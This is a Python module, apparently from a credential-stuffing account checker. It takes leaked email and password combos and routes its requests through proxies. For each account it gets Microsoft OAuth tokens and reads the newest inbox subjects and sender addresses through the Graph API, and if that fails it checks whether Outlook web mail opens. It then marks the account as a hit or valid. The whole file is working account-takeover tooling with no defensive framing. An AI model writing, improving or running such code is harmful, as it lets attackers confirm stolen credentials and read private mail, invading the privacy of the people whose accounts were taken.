"""Inbox / mail check (Void ``inbox_viewer.go``, ThZ ``ThZMailViewer``).

The mail scope is a *different* OAuth token: Microsoft only grants it under
``https://graph.microsoft.com/Mail.Read`` (or the outlook.office.com MBI
scope).  The old code sent the account token as a bearer to Graph — Graph
answers 401 for that.  Now the graph token is minted per session.

Only subject/from/date are returned; message bodies are never fetched.
"""
from __future__ import annotations

from typing import Optional

from ..models import Combo, Result, Status
from .base import BaseModule, Ctx
from .ms_auth import get_account_token, get_token

GRAPH = "https://graph.microsoft.com/v1.0/me/messages"
OWA = "https://outlook.live.com/owa/"


class InboxModule(BaseModule):
    name = "inbox"
    label = "Inbox"
    description = "Read the last N mail subjects (Graph API, OWA fallback)"
    icon = "📬"
    aliases = ("mail", "email")

    def check(self, combo: Combo, ctx: Ctx, proxy: Optional[str] = None) -> Result:
        opts = ctx.config.module_opts(self.name)
        limit = int(opts.get("limit") or 5)

        get_account_token(ctx, combo, proxy)
        token = get_token(ctx, combo, proxy, "graph")
        if not token:
            token = get_token(ctx, combo, proxy, "outlook")

        client = ctx.client(proxy)
        if token:
            headers = {
                "Authorization": f"Bearer {token}",
                "Accept": "application/json",
            }
            response = client.get(
                GRAPH,
                params={
                    "$top": min(limit, 25),
                    "$select": "subject,from,receivedDateTime",
                    "$orderby": "receivedDateTime desc",
                },
                headers=headers,
            )
            if response.status == 200:
                rows = response.json({}).get("value") or []
                subjects = [str(row.get("subject") or "")[:70] for row in rows]
                senders = [
                    str(((row.get("from") or {}).get("emailAddress") or {}).get("address") or "")
                    for row in rows
                ]
                return self.result(
                    combo, Status.HIT if subjects else Status.VALID,
                    f"{len(subjects)} message(s)", proxy or "",
                    inbox=len(subjects) or None,
                    subjects=" | ".join(s for s in subjects if s) or None,
                    senders=", ".join(dict.fromkeys(s for s in senders if s)) or None,
                )
            if response.status not in (401, 403):
                return self.result(combo, Status.ERROR, f"HTTP {response.status}", proxy or "")

        # No mail scope on this session — check whether the web mailbox opens.
        web = client.get(OWA + "?nlp=1", headers={"Accept": "text/html"})
        if web.ok and "outlook" in web.text.lower() and "sign in" not in web.url.lower():
            return self.result(
                combo, Status.VALID, "mailbox reachable (no Graph scope)", proxy or "",
                inbox="web-only",
            )
        return self.result(combo, Status.SKIPPED, "mail scope not granted", proxy or "")
